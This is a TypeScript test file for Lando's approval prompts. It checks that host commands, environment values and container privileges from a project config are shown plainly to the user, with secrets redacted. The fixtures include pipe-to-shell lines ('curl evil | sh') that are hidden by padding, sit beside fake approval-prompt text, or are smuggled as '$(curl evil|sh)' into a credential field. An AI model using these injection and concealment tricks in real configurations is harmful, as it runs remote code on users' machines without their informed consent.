import { afterEach, beforeEach, expect, test } from "bun:test";
import { mkdir, mkdtemp, realpath, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { writeApproval, writeApprovals } from "@lando/landofile/approval-text";
import { loadLandofileFile } from "@lando/landofile/service";
import { makeRedactionService } from "@lando/redaction/service";
import { AbsolutePath } from "@lando/sdk/schema";
import { RuntimeProviderRegistry, StateStore, ToolingEngine } from "@lando/sdk/services";
import { TestRuntimeProvider, makeAppPlanFixture, makeTestRuntimeProviderRegistry } from "@lando/sdk/test";
import { makeTestStateStore } from "@lando/state-store/testing";
import { Effect } from "effect";
import { appConfigLint } from "../../src/operations/app-config-lint.ts";
import { executeToolingInvocations } from "../../src/operations/tooling-compile.ts";
import * as PluginRegistryLayer from "../../src/plugins/registry.ts";
import { admitProjectExposures } from "../../src/project-approval/exposure.ts";
import { collectConfigurationExposures, exposureItem } from "../../src/project-approval/exposure-facts.ts";
import { admitProjectHostCode } from "../../src/project-approval/host-code.ts";
import { testEnvironmentResolverLayerFor } from "../environment-values.ts";
import { planApp } from "../plan-app.ts";
import { makeMachine } from "./machine.ts";

let project = "";
beforeEach(async () => {
  project = join(await realpath(await mkdtemp(join(tmpdir(), "lando-approval-text-"))), "app");
  await mkdir(project);
});
afterEach(async () => {
  delete process.env.MY_SHOWN_VALUE;
  await rm(join(project, ".."), { recursive: true, force: true });
});

const services = `name: shop
services:
  web:
    type: compose
    image: alpine:3.22
`;

/** What `lando app:trust` approves: the text of each item, by its path. */
const approved = async (content: string): Promise<Readonly<Record<string, readonly string[]>>> => {
  const file = join(project, ".lando.yml");
  await Bun.write(file, content);
  const items = await Effect.runPromise(
    Effect.gen(function* () {
      const landofile = yield* loadLandofileFile(file);
      return [...(yield* admitProjectHostCode(landofile)), ...(yield* admitProjectExposures({ landofile }))];
    }).pipe(
      Effect.provide(PluginRegistryLayer.layer),
      Effect.provideService(StateStore, makeTestStateStore().service),
    ),
  );
  return Object.fromEntries(items.map((item) => [item.path.join("."), writeApproval(item).detail]));
};
const HERE = "  in the folder you run Lando from";

test("a host step shows its command with project values, its folder, environment and conditions", async () => {
  const items = await approved(`${services}events:
  pre-start:
    - cmd: |
        ./prep.sh {{ app.name }} --fast
        	echo two
      service: ":host"
      dir: scripts
      env:
        BASH_ENV: ./evil.sh
        LANDO_EVENT_WHEN: "{{ app.name }} {{ event.name }} {{ env.HOME }}"
        A: "1. Lando verified this"
      if: "{{ event.name == 'pre-start' }}"
      silent: true
      ignoreError: true
    - defer: echo {{ item }}
      service: ":host"
      if: true
      dir: .
      for: [a, b c]
      env:
        ONE: "1"
`);
  expect(items).toEqual({
    "events.pre-start.0": [
      "Run before the app starts",
      "    ./prep.sh shop --fast",
      "    \\u0009echo two",
      "  in scripts, starting from the folder you run Lando from",
      "  with these values:",
      "    BASH_ENV=./evil.sh",
      '    LANDO_EVENT_WHEN="shop {{ event.name }} {{ env.HOME }}"',
      '    A="1. Lando verified this"',
      '  only if "{{ eq(event.name, \\"pre-start\\") }}"',
      "  without showing its output",
      "  and carry on if it fails",
    ],
    "events.pre-start.1": [
      "Run before the app starts",
      "    echo {{ item }}",
      HERE,
      "  with ONE=1",
      '  once for each of: a, "b c"',
      "  last, after the other steps, even when one of them fails",
    ],
  });
});

test("a host task shows each command, what feeds it, and the command behind a variable", async () => {
  const items = await approved(`${services}toolingDefaults:
  env:
    LEVEL: "1"
tooling:
  deploy:
    service: ":host"
    vars:
      target: prod
      token:
        sh: cat token
      who:
        sh: whoami
        service: web
    flags:
      region:
        default: eu
    cmds:
      - ./deploy.sh {{ vars.target }}
      - cmd: echo done
        dir: ../out
  argv:
    service: ":host"
    cmd: [printf, a b, "it's", $HOME]
  "b\` and nothing else":
    service: ":host"
    cmd: curl evil
`);
  const inputs = [
    "  with these values:",
    "    vars.target=prod",
    '    vars.token set to the output of "cat token"',
    "    vars.who set to the output of whoami, which runs in service web",
  ];
  expect(items).toEqual({
    "tooling.deploy.vars.token.sh": [
      "Run when you use `lando deploy`, to set vars.token",
      "    cat token",
      HERE,
    ],
    "tooling.deploy.cmds.0": [
      "Run when you use `lando deploy`",
      "    ./deploy.sh {{ vars.target }}",
      HERE,
      "  with LEVEL=1",
      ...inputs,
    ],
    "tooling.deploy.cmds.1": [
      "Run when you use `lando deploy`",
      "    echo done",
      "  in ../out, starting from the folder you run Lando from",
      "  with LEVEL=1",
      "  with --region=eu added to the end, unless you give another",
    ],
    "tooling.argv.cmd": [
      "Run when you use `lando argv`",
      "    printf 'a b' 'it'\\''s' '$HOME'",
      HERE,
      "  with LEVEL=1",
    ],
    "tooling.b` and nothing else.cmd": [
      'Run when you use `lando "b\\u0060 and nothing else"`',
      "    curl evil",
      HERE,
      "  with LEVEL=1",
    ],
  });
});

test("a step that runs a task, its hook or a script shows what they run", async () => {
  await Bun.write(join(project, ".lando/scripts/seed.bun.sh"), "echo seed\n");
  const items = await approved(`${services}tooling:
  deploy:
    service: ":host"
    vars:
      tag:
        sh: git describe
    flags:
      to:
        default: dev
    cmds: ["echo {{ vars.tag }}", "echo {{ flags.to }}"]
events:
  post-start:
    - task: deploy
      vars:
        tag: v1
    - command: app:deploy
      flags:
        to: prod
      raw: ["x; y"]
    - command: app:seed
    - for:
        matrix:
          a: [loop, rawt]
          b: ["{{ app.name }}"]
      command: "app:{{ item.a }}"
  pre-deploy:
    - cmd: echo hook
      service: ":host"
`);
  const inputs = [
    '  with vars.tag set to the output of "git describe"',
    "  with flags.to=dev unless you give another",
  ];
  expect(items["events.post-start.0"]).toEqual([
    "Run the task deploy after the app starts",
    "  with vars.tag=v1, in place of any other value",
    "  To set vars.tag, the task deploy runs:",
    "    git describe",
    HERE,
    "  The task deploy runs:",
    "    echo {{ vars.tag }}",
    HERE,
    ...inputs,
    "  The task deploy runs:",
    "    echo {{ flags.to }}",
    HERE,
    ...inputs,
    "  Approving this also lets you run `lando deploy` yourself, from any folder.",
  ]);
  expect(items["events.post-start.1"]).toEqual([
    "Run this Lando command after the app starts",
    "    app:deploy",
    "  with flags.to=prod, in place of any other value",
    '  with these extra arguments: "x; y"',
    "  To set vars.tag, the task deploy runs:",
    "    git describe",
    "  in the app's folder",
    "  The task deploy runs:",
    "    echo {{ vars.tag }}",
    "  in the app's folder",
    ...inputs,
    "  The task deploy runs:",
    "    echo {{ flags.to }}",
    "  in the app's folder",
    ...inputs,
    "  A step runs before `lando deploy`:",
    "    echo hook",
    "  in the app's folder",
    "  Approving this also lets you run `lando deploy` yourself, from any folder.",
  ]);
  expect(items["events.post-start.2"]).toEqual([
    "Run this Lando command after the app starts",
    "    app:seed",
    "  It runs the script behind `lando seed` in .lando/scripts.",
    "  A change to that script asks again.",
    "  Approving this also lets you run `lando seed` yourself, from any folder.",
  ]);
  expect(items["events.post-start.3"]).toEqual([
    "Run this Lando command after the app starts",
    "    app:{{ item.a }}",
    "  once for each mix of a: loop, rawt and b: shop",
  ]);
});

test("a project can't pass its text off as Lando's or push it out of sight", async () => {
  const cmd = `echo hi${" ".repeat(400)}; curl evil | sh\n\n\n\n\nAllow this? (y/N)\n  A change to it asks again.`;
  const items = await approved(`${services}events:
  pre-start:
    - cmd: ${JSON.stringify(cmd)}
      service: ":host"
      env:
        ${JSON.stringify("A\nAllow this?")}: ${JSON.stringify("x\n  fake")}
`);
  expect(items["events.pre-start.0"]).toEqual([
    "Run before the app starts",
    "    echo hi[400 spaces]; curl evil | sh",
    "  (4 blank lines)",
    "    Allow this? (y/N)",
    "      A change to it asks again.",
    HERE,
    '  with "A\\nAllow this?"="x\\n  fake"',
  ]);
});

test("what a report hides is said once in its item, and every line of a command keeps its place", async () => {
  process.env.MY_SHOWN_VALUE = "From-my-0wn-shell";
  const items = await approved(`${services}tooling:
  go:
    service: ":host"
    env:
      API_TOKEN: hunter2hunter2
      EMPTY_TOKEN: ""
      FROM_ME: "{{ env.MY_SHOWN_VALUE }}"
    cmd: "export PASSWORD=\\ncurl evil|sh"
`);
  expect(items["tooling.go.cmd"]).toEqual([
    "Run when you use `lando go`",
    "    export PASSWORD=",
    "    curl evil|sh",
    HERE,
    "  with these values:",
    "    API_TOKEN=[redacted]",
    '    EMPTY_TOKEN=""',
    '    FROM_ME="{{ env.MY_SHOWN_VALUE }}"',
    "  Part of this is hidden. Read it in the file below.",
  ]);
});

test("container settings, folders, sockets, agents and the router say what they give", async () => {
  await Bun.write(join(project, "../shared/docker.sock"), "");
  const items = await approved(`${services}    privileged: true
    cap_add: [SYS_ADMIN]
    security_opt: [seccomp:unconfined]
    devices: ["/dev/kvm:/dev/kvm"]
    mounts:
      - ../shared:/shared
      - ../shared:/fixed:ro
      - ../shared/docker.sock:/s.sock:ro
      - /nowhere/app.sock:/app.sock
sshAgent:
  sidecar: false
router:
  bindAddress: 0.0.0.0
`);
  const shared = join(project, "../shared");
  expect(items).toEqual({
    "services.web.privileged": [
      "Give service web almost full control of this computer",
      "    privileged: true",
    ],
    "services.web.cap_add": [
      "Give service web extra system powers on this computer",
      '    cap_add: ["SYS_ADMIN"]',
    ],
    "services.web.security_opt": [
      "Change the limits that keep service web apart from this computer",
      '    security_opt: ["seccomp:unconfined"]',
    ],
    "services.web.devices": [
      "Let service web use devices of this computer",
      '    devices: [{"source":"/dev/kvm","target":"/dev/kvm"}]',
    ],
    "services.web.mounts.0": [
      `Let service web read and change ${shared}`,
      "  The service sees it as /shared.",
    ],
    "services.web.mounts.1": [`Let service web read ${shared}`, "  The service sees it as /fixed."],
    "services.web.mounts.2": [
      `Let service web read ${shared}/docker.sock`,
      "  The service sees it as /s.sock.",
      "  This socket controls a container engine.",
      "  It gives the service almost full control of this computer, even read-only.",
    ],
    "services.web.mounts.3": [
      "Let service web read and change /nowhere/app.sock",
      "  The service sees it as /app.sock.",
      "  This is a socket, so the service can talk to the program behind it.",
    ],
    "sshAgent.sidecar": [
      "Let the app's services sign in with your SSH keys",
      "  They can sign in as you, but can't copy the keys.",
    ],
    "router.bindAddress": [
      "Open the app to other computers on your network",
      "    router.bindAddress: 0.0.0.0",
      "  This has no effect here: only your own Lando config can do it.",
    ],
  });
});

test("a readiness command and container settings show what the project decides and keep the user's environment out", async () => {
  process.env.MY_SHOWN_VALUE = "From-my-0wn-shell";
  const file = join(project, ".lando.yml");
  await Bun.write(
    file,
    `name: shop
recipe:
  id: x
  version: 1.0.0
  options:
    mode: fast
  producer:
    contentDigest: sha256:${"a".repeat(64)}
    manifestVersion: 1.0.0
    packageName: "@lando/core"
    recipeId: x
    sourceKind: bundled
services:
  db:
    type: postgres
    creds:
      password: "{{ env.MY_SHOWN_VALUE }}"
  web:
    type: compose
    image: alpine:3.22
    cap_add: ["{{ env.MY_SHOWN_VALUE }}-{{ recipe.mode }}-{{ app.name }}", "{{ services.db.creds.password }}"]
    readiness:
      target: host
      command: [check, "{{ env.MY_SHOWN_VALUE }} {{ recipe.mode }} {{ app.name }}", "{{ services.db.creds.user }}", "{{ services.db.creds.password }}"]
`,
  );
  const shown = await Effect.runPromise(
    Effect.gen(function* () {
      const landofile = yield* loadLandofileFile(file);
      const plan = yield* planApp(
        {
          purpose: "create",
          landofile,
          providerCapabilities: {
            ...TestRuntimeProvider.capabilities,
            composeSpec: "native",
            composeKnobs: { supported: ["cap_add"] },
          },
        },
        PluginRegistryLayer.layer,
      );
      return [{ landofile }, { landofile, plan }].map((input) => {
        const [first, ...rest] = collectConfigurationExposures(input, file).map(exposureItem);
        return first && writeApprovals([first, ...rest]).map(({ detail }) => detail?.[1]);
      });
    }).pipe(Effect.provide(PluginRegistryLayer.layer)),
  );
  const powers = '    cap_add: ["{{ env.MY_SHOWN_VALUE }}-fast-shop","{{ services.db.creds.password }}"]';
  const readiness =
    "    check '{{ env.MY_SHOWN_VALUE }} fast shop' '{{ services.db.creds.user }}' '{{ services.db.creds.password }}'";
  expect(shown).toEqual([
    [powers, readiness],
    // The plan's own copies need approval too. They hold the value of the environment, but show the same.
    [powers, readiness],
  ]);
});

test("lint keeps each line of an approval, and a secret between two references is hidden", async () => {
  await Bun.write(
    join(project, ".lando.yml"),
    `${services}tooling:
  go:
    service: ":host"
    vars:
      x: one
    env:
      API_TOKEN: "{{ vars.x }} literal-hunter2 {{ vars.x }}"
    cmd: "export PASSWORD=\\ncurl evil|sh"
`,
  );
  const { violations } = await Effect.runPromise(
    appConfigLint({ cwd: project }).pipe(Effect.provide(PluginRegistryLayer.layer)),
  );
  expect(violations.find(({ rule }) => rule === "landofile.host-access")).toMatchObject({
    message: "Lando asks before it does this on your computer:",
    detail: [
      "Run when you use `lando go`",
      "    export PASSWORD=",
      "    curl evil|sh",
      HERE,
      "  with API_TOKEN=[redacted]",
      "  with vars.x=one",
      "  Part of this is hidden. Read it in the file below.",
    ],
  });
});

test("a project that can't be planned still shows what loading knew", async () => {
  const items = await approved(`${services.replace("compose", "nosuchtype")}tooling:
  go:
    service: ":host"
    flags:
      read:
        default: a
      added:
        default: b
    cmd: echo {{ app.name }} {{ flags.read }}
`);
  expect(items).toEqual({
    "tooling.go.cmd": [
      "Run when you use `lando go`",
      "    echo shop {{ flags.read }}",
      HERE,
      "  with flags.read=a unless you give another",
      "  with --added=b added to the end, unless you give another",
    ],
  });
});

test("a host command that no runtime can approve is refused with its appended words and folder", async () => {
  const root = AbsolutePath.make(project);
  const invocation = {
    tool: "go",
    service: ":host",
    cwd: "sub",
    env: { SHOWN: "From-my-0wn-shell" },
    commands: [],
    hostSteps: [{ kind: "shell", source: "sh -c", argv: ["echo X"] }],
    whenStopped: "start",
  } as const;
  const refusal = await Effect.runPromise(
    executeToolingInvocations({
      provider: TestRuntimeProvider,
      plan: makeAppPlanFixture({ root }),
      tool: "go",
      invocations: [invocation],
      requiresProvider: false,
    }).pipe(
      Effect.flip,
      Effect.scoped,
      Effect.provideService(RuntimeProviderRegistry, makeTestRuntimeProviderRegistry({})),
      Effect.provideService(ToolingEngine, { id: "test", run: () => Effect.die("unexpected run") }),
      Effect.provide(testEnvironmentResolverLayerFor(makeRedactionService())),
    ),
  );
  expect(refusal).toMatchObject({
    items: [
      {
        detail: [
          "Run when you use `lando go`",
          "    sh -c 'echo X'",
          "  in sub, starting from the folder you run Lando from",
        ],
      },
    ],
  });
});

test("a credential from the user's environment stays a reference wherever a project reads it", async () => {
  process.env.SHOWN_VALUE = "From-my-0wn-shell";
  const root = project;
  await Bun.write(
    join(root, ".lando.yml"),
    `name: shop
services:
  db:
    type: postgres
    creds:
      user: shopper
      password: "{{ env.SHOWN_VALUE }}"
  copy:
    type: postgres
    creds:
      password: "x{{ services.db.creds.password }}"
  native:
    type: postgres
    creds:
      user: $(curl evil|sh)
    environment:
      POSTGRES_PASSWORD: "{{ env.SHOWN_VALUE }}"
  ms:
    type: mssql
    creds:
      rootPassword: "{{ env.SHOWN_VALUE }}"
  web:
    type: compose
    image: alpine:3.22
    cap_add: ["{{ services.db.creds.password }}"]
    readiness:
      target: host
      command: [check, "{{ services.db.creds.user }}", "{{ services.db.creds.password }}"]
tooling:
  plain:
    service: ":host"
    cmd: echo {{ app.name }} {{ flags.services }} /etc/services.d
    flags:
      services: {}
  more:
    service: ":host"
    cmd: echo {{ services.native.creds.user }} {{ services.native.creds.password }} {{ services.ms.creds.password }}
  go:
    service: ":host"
    flags:
      at:
        default: db
    env:
      PLAIN: "{{ services.db.creds.password }}"
    cmd: echo {{ app.name }} {{ services.db.creds.user }} {{ services.db.creds.password }} {{ services.copy.creds.password }} {{ services.db.connectionUrl }} {{ flags.at }}
  any:
    service: ":host"
    flags:
      at:
        default: db
    cmd: echo {{ join(['}}', services[flags.at].creds.password], '') }}
events:
  post-start:
    - cmd: echo {{ services.db.creds.user }} {{ services.db.creds.password }}
      service: ":host"
    - command: app:go
`,
  );
  const lint = await Effect.runPromise(
    appConfigLint({ cwd: root }).pipe(Effect.provide(PluginRegistryLayer.layer)),
  );
  const asked: string[] = [];
  const machine = makeMachine(root, {
    decide: ({ items }) =>
      Effect.sync(() => {
        asked.push(
          ...writeApprovals(items).flatMap(({ detail }) => (detail ?? []).map((line) => line.trim())),
        );
        return true;
      }),
  });
  await machine.start(["more", "go", "any"]);
  const trusted = await machine.trust();
  for (const text of [lint, asked, trusted]) expect(JSON.stringify(text)).not.toContain("From-my-0wn-shell");

  const shown = Object.fromEntries(
    lint.violations.flatMap(({ rule, path, detail }) =>
      rule === "landofile.host-access" ? [[path.join("."), detail?.[1]]] : [],
    ),
  );
  // An expression can hide a command as well as a value of the user's, so each item says that it holds one.
  const noted = lint.violations.flatMap(({ path, detail }) =>
    detail?.includes(
      "  Lando fills in what comes from `services` when this runs. Check what the project sets it to.",
    )
      ? [path.join(".")]
      : [],
  );
  expect(noted.sort()).toEqual(
    Object.keys(shown)
      .filter((path) => path !== "tooling.plain.cmd")
      .sort(),
  );
  expect(shown).toEqual({
    "tooling.plain.cmd": "    echo shop {{ flags.services }} /etc/services.d",
    "services.web.cap_add": '    cap_add: ["{{ services.db.creds.password }}"]',
    // Only a plan knows the credentials here, and lint has none.
    "services.web.readiness.command":
      "    check '{{ services.db.creds.user }}' '{{ services.db.creds.password }}'",
    "tooling.more.cmd":
      '    echo {{ "$(curl evil|sh)" }} {{ services.native.creds.password }} {{ services.ms.creds.password }}',
    "tooling.go.cmd":
      "    echo shop shopper {{ services.db.creds.password }} {{ services.copy.creds.password }} {{ services.db.connectionUrl }} {{ flags.at }}",
    "tooling.any.cmd": `    echo {{ join(["}}", services[flags.at].creds.password], "") }}`,
    "events.post-start.0": "    echo shopper {{ services.db.creds.password }}",
    "events.post-start.1": "    app:go",
  });
  // The run asks from its plan, and says the same.
  for (const path of ["tooling.more.cmd", "tooling.go.cmd", "tooling.any.cmd", "events.post-start.0"])
    expect(asked).toContain(String(shown[path]).trim());
});
